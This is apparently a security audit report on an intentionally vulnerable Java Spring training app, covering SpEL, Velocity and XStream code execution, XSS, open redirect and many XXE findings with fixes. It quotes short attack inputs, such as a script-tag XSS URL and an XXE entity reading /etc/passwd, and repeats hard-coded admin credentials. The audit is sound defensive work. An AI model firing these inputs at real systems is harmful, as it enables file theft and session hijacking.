- **Explanation**: The `template` method parameter is bound directly from the HTTP request query string (`/ssti/velocity?template=...`) with no validation, sanitization, or authentication, and it is passed verbatim to `Velocity.evaluate(...)`. Velocity evaluates the template as code; because the latest Velocity versions still allow reflection/method invocation (e.g., reaching `java.lang.Runtime` via `getClass().forName(...)`), an attacker can execute arbitrary code in the JVM — e.g., spawn processes, read/write files, or pivot into the host. The return type (`void`) and unused output do not matter — the exploit is side-effect based (process execution, file access). Any unauthenticated remote user can reach this endpoint and achieve code execution with the privileges of the application. Fix by never passing attacker-controlled strings to `Velocity.evaluate`/`compile`; render a fixed server-side template with only trusted data in the context, or drop Velocity for user templates entirely.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] User-controlled SpEL expression evaluated (RCE) in `spel_vuln1`
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-94
- **Evidence**:
```
    @RequestMapping("/spel/vuln1")
    public String spel_vuln1(String value) {
        ExpressionParser parser = new SpelExpressionParser();
        return parser.parseExpression(value).getValue().toString();
    }
```
- **Explanation**: The `value` request parameter is passed unsanitized directly to `SpelExpressionParser`, which builds and executes a full SpEL expression against the runtime environment. The file's own documented example demonstrates that an attacker-supplied expression can invoke `java.lang.Runtime` to execute operating system commands. Because the parsed expression is fully attacker-controlled and evaluated with the normal expression machinery, an unauthenticated remote caller can obtain arbitrary code execution in the JVM (the documented example in the comments uses `Runtime.exec(...)`). The endpoint is also a `@RestController` with no authorization checks, so exposure is unauthenticated.

### [CRITICAL] User-controlled SpEL expression evaluated (RCE) in `spel_vuln2`
- **File**: `src/main/java/org/joychou/controller/SpEL.java:39`
- **CWE**: CWE-94
- **Evidence**:
```
        StandardEvaluationContext context = new StandardEvaluationContext();
        SpelExpressionParser parser = new SpelExpressionParser();
        Expression expression = parser.parseExpression(value, new TemplateParserContext());
        Object x = expression.getValue(context);    // trigger vulnerability point
        return x.toString();   // response
```
- **Explanation**: The attacker-controlled `value` is parsed with a `TemplateParserContext` and evaluated with a `StandardEvaluationContext`, which permits full SpEL evaluation (type references via `T(...)`, static method calls, method invocation on objects). The comment itself flags this as the trigger point and the documented example uses `T(java.lang.Runtime).getRuntime().exec(...)`. Any remote caller can therefore execute arbitrary expressions in the server's JVM, yielding remote code execution and full application compromise. Note the other endpoint (`spel/sec`) uses `SimpleEvaluationContext.forReadOnlyDataBinding()`, which is the safe pattern — this endpoint deliberately deviates from it.

Note: the `spel/sec` endpoint (`:48`) is the properly hardened variant and is not reported as vulnerable.

## src/main/java/org/joychou/controller/URLRedirect.java

### [MEDIUM] Open redirect via unvalidated `redirect:` view
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:33`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The `url` request parameter is concatenated directly into a Spring redirect view and sent straight into the `Location` header with no validation or allow-listing. An attacker can call `/urlRedirect/redirect?url=https://evil.example.com/phish` and the browser is redirected to an attacker-controlled site with the legitimate application's origin/context, enabling phishing, credential harvesting, and bypassing any user trust in the original domain.

### [MEDIUM] Open redirect via unvalidated `Location` header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:45`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The raw `url` parameter is placed into the `Location` header (with a 301 permanent status) with no allow-list or scheme/host check. Any external URL is followed by the browser, so an attacker can craft links (e.g., `/urlRedirect/setHeader?url=https://attacker.example/...`) that silently send users off-site, again enabling phishing/social-engineering through the trusted application origin.

### [MEDIUM] Open redirect via unvalidated `sendRedirect`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:56`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: `HttpServletResponse.sendRedirect` is called with the untrusted `url` parameter, producing an unauthenticated 302 redirect to any external origin. This is a classic open-redirect endpoint suitable for credential phishing, bypassing referrer/origin-based trust, and chaining with other application features.

### [MEDIUM] Uncontrolled internal forward to attacker-specified path
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:68`
- **CWE**: CWE-284
- **Evidence**:
```java
String url = request.getParameter("url");
RequestDispatcher rd = request.getRequestDispatcher(url);
try {
    rd.forward(request, response);
} catch (Exception e) {
    e.printStackTrace();
}
```
- **Explanation**: The attacker controls the forward target via the `url` parameter. Forwards via `RequestDispatcher` are dispatched through the `FORWARD` dispatcher and may bypass filters/authentication/authorization logic that only apply to direct `REQUEST` dispatches (e.g., security filters registered for `REQUEST` only). An attacker can therefore forward to arbitrary internal paths in the application (e.g., restricted or administrative endpoints, internal views) and receive their responses, gaining unauthorized access to internal functionality.

_No other concrete vulnerabilities were identified in the shown code; the `/sendRedirect/sec` endpoint relies on `SecurityUtil.checkURL(...)`, whose behavior is not verifiable from this file (its internal logic was not provided)._

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS — unescaped parameter echoed in response body
- **File**: `src/main/java/org/joychou/controller/XSS.java:29`
- **CWE**: CWE-79
- **Evidence**:
```
@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The `xss` query parameter is returned verbatim in the HTTP response body. An attacker crafts a link/CSRF-able request such as `/xss/reflect?xss=<script>alert(1)</script>`; when the victim's browser navigates to it, the script executes in the application's origin. This achieves session theft, arbitrary actions in the victim's name, etc. No encoding, scrubbing, or safe-HTML filtering is applied (the `safe`/`encode` helper is not used on this path).

### [HIGH] Stored XSS — cookie set from raw input and echoed unescaped
- **File**: `src/main/java/org/joychou/controller/XSS.java:42`
- **CWE**: CWE-79
- **Evidence**:
```
@RequestMapping("/stored/store")
@ResponseBody
public String store(String xss, HttpServletResponse response) {
    Cookie cookie = new Cookie("xss", xss);
    response.addCookie(cookie);
    return "Set param into cookie";
}

@RequestMapping("/stored/show")
@ResponseBody
public String show(@CookieValue("xss") String xss) {
    return xss;
}
```
- **Explanation**: An attacker submits `/xss/stored/store?xss=<script>alert(1)</script>`. The payload is written into a persistent `xss` cookie with no encoding or sanitization (and no `HttpOnly`/`SameSite`/`Secure` flags). Every later request to `/xss/stored/show` — for the attacker or for any victim carrying that cookie — echoes the stored payload back verbatim in the response body. This turns one attacker request into a durable XSS payload delivered on subsequent visits, executing attacker script in whatever origin/context consumes the endpoint.

### [LOW] Cookie set without security attributes
- **File**: `src/main/java/org/joychou/controller/XSS.java:43`
- **CWE**: CWE-1004 (missing HTTPOnly cookie attribute) / CWE-614
- **Evidence**:
```
Cookie cookie = new Cookie("xss", xss);
response.addCookie(cookie);
```
- **Explanation**: The cookie is created with no `HttpOnly`, `Secure`, or `SameSite` attributes. Without `HttpOnly` the value is readable via client-side JavaScript (`document.cookie`), directly enabling the stored-XSS path above and allowing exfiltration of the stored payload to attacker-controlled origins whenever page script can run. Without `Secure`/`SameSite` it is transmitted over plaintext HTTP and sent on cross-site requests, weakening the overall boundary of the persisted XSS payload.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Unauthenticated XStream arbitrary type deserialization leading to RCE
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **CWE**: CWE-502
- **Evidence**:
```
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The `/xstream` endpoint accepts an attacker-controlled request body and deserializes it with `XStream.fromXML()`. The code explicitly sets `AnyTypePermission.ANY`, permitting instantiation of *any* class present on the classpath (including attacker-controlled/gadget classes such as `com.sun.rowset.JdbcRowSetImpl`, `jakarta.xml.bind` / `sun.reflect` chains, or Spring/POJIT gadgets depending on the environment). An unauthenticated remote attacker can POST a crafted XML payload and achieve arbitrary class instantiation/method invocation, which on vulnerable payloads yields arbitrary code execution (e.g., via reflection or exec chains). Despite the comment claiming this is "fixed" by updating XStream to 1.4.11, the explicit `AnyTypePermission.ANY` defeats that protection — any version is affected. The fix is to remove the blanket `ANY` permission (deny by default), restrict to an allow-list of safe types, and/or avoid XStream for untrusted input entirely.

## src/main/java/org/joychou/controller/XXE.java

### [CRITICAL] Unsafe XML parsing with content reflection (file disclosure)
- **File**: `src/main/java/org/joychou/controller/XXE.java:239`
- **CWE**: CWE-611 (Improper Restriction of XML External Entity Reference)
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
```
- **Explanation**: No secure-processing/DOCTYPE/external-entity restrictions are set on the `DocumentBuilderFactory`. An attacker can POST an XML document containing a DOCTYPE with external general entities (e.g. `<!ENTITY xxe SYSTEM "file:///etc/passwd">`), and the parser resolves the entity. Worse, the endpoint then walks the document and returns `node.getTextContent()` of every child node in the HTTP response body, directly reflecting the contents of attacker-chosen local files (or internal URLs if the parser/JDK allows them). This is a directly exploitable server-side file disclosure.

### [HIGH] XXE via SAXReader (dom4j) with no entity restrictions
- **File**: `src/main/java/org/joychou/controller/XXE.java:129`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXReader reader = new SAXReader();
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: The dom4j `SAXReader` is used with no `disallow-doctype-decl` / external-entity features disabled. An attacker POSTs XML with a DOCTYPE and external entities; the parser resolves them. Without a fix (e.g. upgrading dom4j to ≥2.1.1), entities referencing local files or internal URLs are resolved by the server, enabling file read and SSRF-style attacks.

### [HIGH] XXE via SAXBuilder (JDOM2) with no entity restrictions
- **File**: `src/main/java/org/joychou/controller/XXE.java:92`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXBuilder builder = new SAXBuilder();
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: `org.jdom2.input.SAXBuilder` is instantiated without disabling DOCTYPE or external entities. A DOCTYPE with external general/parameter entities in the request body is processed by the server, allowing local file reads and out-of-band/internal network probes.

### [HIGH] XXE via XMLReaderFactory (raw SAX reader)
- **File**: `src/main/java/org/joychou/controller/XXE.java:53`
- **CWE**: CWE-611
- **Evidence**:
```java
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: `XMLReaderFactory.createXMLReader()` returns a reader with default (entity-permitting) settings. The uncontrolled request body is parsed, so a malicious XML payload with external entities is resolved server-side, enabling arbitrary local file disclosure and internal-URL access.

### [HIGH] XXE via SAXParserFactory (SAXParser)
- **File**: `src/main/java/org/joychou/controller/XXE.java:166`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: No `disallow-doctype-decl`, `external-general-entities`, or `external-parameter-entities` features are set on the factory, so the parser honors DOCTYPE-declared external entities. Attacker-controlled XML triggers entity resolution against local files or internal services.

### [HIGH] XXE via Digester
- **File**: `src/main/java/org/joychou/controller/XXE.java:204`
- **CWE**: CWE-611
- **Evidence**:
```java
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: Apache Digester is used with no parser feature restrictions. A request body with a DOCTYPE and external entities is parsed by the server, allowing file reads and internal-network access.

### [HIGH] XXE via DocumentBuilder with XInclude support
- **File**: `src/main/java/org/joychou/controller/XXE.java:292`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
```
- **Explanation**: XInclude is explicitly enabled and no secure-processing/DOCTYPE/entity restrictions are applied. An attacker can supply XML with XInclude directives (and external entities) causing the server to read local files or fetch internal resources (e.g. `<xi:include href="file:///etc/passwd"/>`), and the parsed tree is then processed/logged.

### [HIGH] XXE via DocumentBuilder via SAXParser/XMLReader (second /XMLReader/vuln endpoint)
- **File**: `src/main/java/org/joychou/controller/XXE.java:348`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: The SAXParserFactory is created with no feature restrictions, so the resulting XMLReader resolves external entities in the attacker-supplied body. This is the same class of unauthenticated server-side file-read / internal-network primitive as the other unprotected endpoints.

### [HIGH] XXE via dom4j DocumentHelper.parseText
- **File**: `src/main/java/org/joychou/controller/XXE.java:391`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: `DocumentHelper.parseText` is called with no parser configuration. The code comment itself notes the fix is upgrading dom4j to ≥2.1.1 to disable ENTITY — on older versions, a request body with a DOCTYPE and external entities is resolved server-side, enabling file disclosure of arbitrary local files (or internal URLs).

### [HIGH] XXE via xmlbeam @XBRead projection payload (CVE-2018-1259)
- **File**: `src/main/java/org/joychou/controller/XXE.java:419`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
```
- **Explanation**: The payload is bound through `@ProjectedPayload` with xmlbeam's `@XBRead("//userName")` annotation (the CVE-2018-1259 surface). The library parses attacker-controlled XML without disabling external entities; a DOCTYPE-bearing XML body triggers entity resolution by the server. The `user.getUserName()` value is also echoed back in the response, which can be combined with entity-expansion attacks and leaks parsed content.

### [LOW] Exception details returned to client (information disclosure)
- **File**: `src/main/java/org/joychou/controller/XXE.java:257`
- **CWE**: CWE-209 (Information Exposure Through Error Message)
- **Evidence**:
```java
} catch (Exception e) {
    e.printStackTrace();
    logger.error(e.toString());
    return e.toString();
}
```
- **Explanation**: The raw exception message is returned to the HTTP client. For the `/DocumentBuilder/vuln` endpoint this can disclose internal file paths, parser internals, and other stack/error details, aiding attackers in crafting further XXE/exploit payloads.

_Note: The companion `/sec` (or `/Sec`) endpoints set the usual `disallow-doctype-decl` / `external-general-entities` / `external-parameter-entities` features and are not reported. The `/vuln` endpoints above are intentionally exploitable; they must not be exposed in any internet-facing deployment._

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] Unauthenticated XXE via Apache POI on attacker-supplied file upload
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping("/readxlsx")
@ResponseBody
public String ooxml_xxe(MultipartFile file) throws IOException {
    XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint accepts an unauthenticated multipart upload and hands the raw stream to Apache POI's `XSSFWorkbook` constructor with no validation, DTD restrictions, or parser configuration. With POI versions 3.10 and below (the version this code targets per the comment; the code is explicitly annotated as vulnerable and the fix requires >= 3.15), the underlying XML parsers process external entities, so an attacker can submit a crafted `.xlsx` (a ZIP container with a malicious `[Content_Types].xml` / sheet XML) containing a `DOCTYPE` with a `SYSTEM` external entity. This allows reading local files (e.g., `file:///etc/passwd`) into the parsed content, and combined with entity expansion (billion laughs) in versions <= 3.14 it also enables denial of service. Impact: unauthenticated arbitrary file disclosure / server resource exhaustion.

### [MEDIUM] Unbounded, unvalidated multipart file upload processed in-request
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:45`
- **CWE**: CWE-400
- **Evidence**:
```java
public String ooxml_xxe(MultipartFile file) throws IOException {
    XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: No size limit, extension check, or content-type validation is performed before the upload stream is parsed and fully iterated in the request thread. An attacker can submit a large ZIP/zip-bomb or many-sheet workbook, forcing the server to allocate large in-memory structures (POI builds the workbook in memory) and exhaust CPU/memory, degrading or crashing the service for all users.

_No vulnerabilities found._ would only apply if the file were clean; it is not.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] Unauthenticated XXE via xlsx-streamer parsing of user-supplied file

- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping("/readxlsx")
public void xllx_streamer_xxe(MultipartFile file) throws IOException {
    StreamingReader.builder().open(file.getInputStream());
}
```
- **Explanation**: The endpoint accepts an attacker-controlled `.xlsx` upload from any unauthenticated client and feeds it directly into `StreamingReader`, which parses the XML inside the archive (e.g. `xl/workbook.xml`) with external entity processing enabled (the class's own comment notes the vuln is fixed only in xlsx-streamer ≥ 2.1.0). A crafted workbook containing a malicious DOCTYPE with external entity declarations can cause the parser to resolve and fetch arbitrary external entities — e.g. reading local files (`file:///etc/passwd` or application secrets) into the parser, or issuing outbound requests to attacker-controlled URLs (SSRF), plus potential resource-exhaustion DoS via entity expansion. Impact depends on the library version (vulnerable if < 2.1.0), but as written the code performs no entity-disabling or input validation, so the XXE is exposed to any reachable caller over the network.

**Notes**: If this repository is intentionally a training/vulnerable-app fixture (the class is labeled a PoC and documents the fix as an update to the dependency), this finding describes that intended-vulnerable state; in any production use it must not ship unpatched. The safe fix is to upgrade xlsx-streamer to ≥ 2.1.0 (or configure the parser to disable DTDs/external entities) and validate/restrict the upload.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hard-coded administrative credentials in source code
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113`
- **CWE**: CWE-798
- **Evidence**:
```
    @Autowired
    public void configureGlobal(AuthenticationManagerBuilder auth) throws Exception {
        auth
                .inMemoryAuthentication()
                .withUser("joychou").password("joychou123").roles("USER").and()
                .withUser("admin").password("admin123").roles("USER", "ADMIN");
    }
```
- **Explanation**: The administrator account (`admin` / `admin123`, role `ADMIN`) and a second account (`joychou` / `joychou123`) are provisioned inline in source control. Anyone with access to the repository (or the shipped artifact, which readily leaks this source) knows valid administrative credentials, enabling full login as ADMIN with no privilege escalation required. In-memory authentication also stores passwords in plaintext in memory with no encoding/rotation, and weak passwords like `admin123` are trivially guessable.

### [MEDIUM] CSRF protection disabled by default
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:31`
- **CWE**: CWE-352
- **Evidence**:
```
    @Value("${joychou.security.csrf.enabled}")
    private Boolean csrfEnabled = false;
```
```
            // return false表示不校验csrf
            if (!csrfEnabled) {
                return false;
            }
            return allowedMethods.contains(request.getMethod());
```
- **Explanation**: The field defaults to `false`, so unless the external property `joychou.security.csrf.enabled` is explicitly set to true, the CSRF matcher returns `false` for every request — i.e., CSRF validation is silently disabled and the `GET`/`POST` write endpoints are fully exposed to cross-site request forgery. Even when enabled, the matcher only validates methods listed in the configurable `csrfMethod` (default `{"POST"}`), so state-changing requests outside that set (e.g., GET endpoints performing actions) bypass CSRF checks entirely. CSRF protection should be on unless explicitly disabled, and the matcher should cover all unsafe HTTP methods.

## src/main/resources/logback-online.xml

_No vulnerabilities found._
